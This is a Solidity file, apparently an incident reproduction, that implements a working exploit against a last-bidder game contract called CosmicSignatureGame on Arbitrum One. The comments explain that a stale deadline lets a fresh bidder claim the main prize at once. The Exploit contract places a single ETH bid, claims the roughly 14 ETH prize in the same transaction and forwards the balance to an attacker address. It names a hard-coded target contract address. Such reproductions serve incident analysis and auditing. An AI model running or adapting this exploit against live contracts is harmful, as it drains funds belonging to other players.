// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-17 CosmicSignatureGame incident (Arbitrum One).
// Same call path as the offline Foundry suite, with no cheats: a single ETH bid off an already
// expired round deadline, then the main-prize claim in the same transaction.
//
// CosmicSignatureGame is a last-bidder game: each ETH bid extends a deadline (mainPrizeTime) and,
// once the deadline passes, the last bidder may claim a share of the whole contract balance as the
// main ETH prize. A bid is supposed to keep the round alive by pushing the deadline forward, but
// the extension is additive off the stored value and is never rebased to now:
//     mainPrizeTime += getMainPrizeTimeIncrement();   // no max(mainPrizeTime, block.timestamp)
// When the round's deadline has already elapsed by more than one increment and nobody has claimed,
// a single bid adds just one increment, leaving the deadline in the past. claimMainPrize()'s gate
// only checks the lower bound (block.timestamp >= mainPrizeTime), so the fresh last bidder claims
// the main prize immediately. bidWithEth and claimMainPrize are both public and unguarded.
//
// The only capital is the bid itself (1.595618610370709239 ETH), supplied as msg.value and dwarfed
// by the 13.982973931727342145 ETH main prize taken back out. Net profit ~12.39 ETH.

interface ICosmicSignatureGame {
    function bidWithEth(int256 randomWalkNftId_, string calldata message_, uint256 bidCstRewardAmountMinLimit_)
        external
        payable;
    function claimMainPrize() external;
    function getNextEthBidPrice() external view returns (uint256);
    function getMainEthPrizeAmount() external view returns (uint256);
    function getDurationUntilMainPrize() external view returns (int256);
}

contract Exploit {
    address payable constant ATTACKER = payable(0x1111111111111111111111111111111111111111);
    ICosmicSignatureGame constant GAME = ICosmicSignatureGame(0x6a714Ae7B5b6eA520F6BCA23d2E609C4Fd5863F2);

    // Stored so the observable read-only calls are not optimized away under viaIR.
    int256 public durationBeforeBid;
    int256 public durationAfterBid;
    uint256 public mainPrizeTaken;

    function run() external payable {
        // The round's deadline is already in the past: getDurationUntilMainPrize() is negative.
        durationBeforeBid = GAME.getDurationUntilMainPrize();

        // One ordinary ETH bid at the current price makes this contract the last bidder.
        uint256 bidPrice = GAME.getNextEthBidPrice();
        GAME.bidWithEth{value: bidPrice}(-1, "", 0);

        // The bug: a bid off an already-expired deadline only adds one increment, so the deadline is
        // STILL in the past (getDurationUntilMainPrize() stays negative) and the prize is claimable now.
        durationAfterBid = GAME.getDurationUntilMainPrize();

        // The main ETH prize that the stale-deadline gate now lets us take.
        mainPrizeTaken = GAME.getMainEthPrizeAmount();

        // Claim the main prize in the same transaction (the gate only checks block.timestamp >= mainPrizeTime).
        GAME.claimMainPrize();

        // Send the whole prize to the attacker EOA.
        ATTACKER.transfer(address(this).balance);
    }

    // Accept the main ETH prize paid directly by the game, and any CosmicSignature NFT minted to the winner.
    receive() external payable {}

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
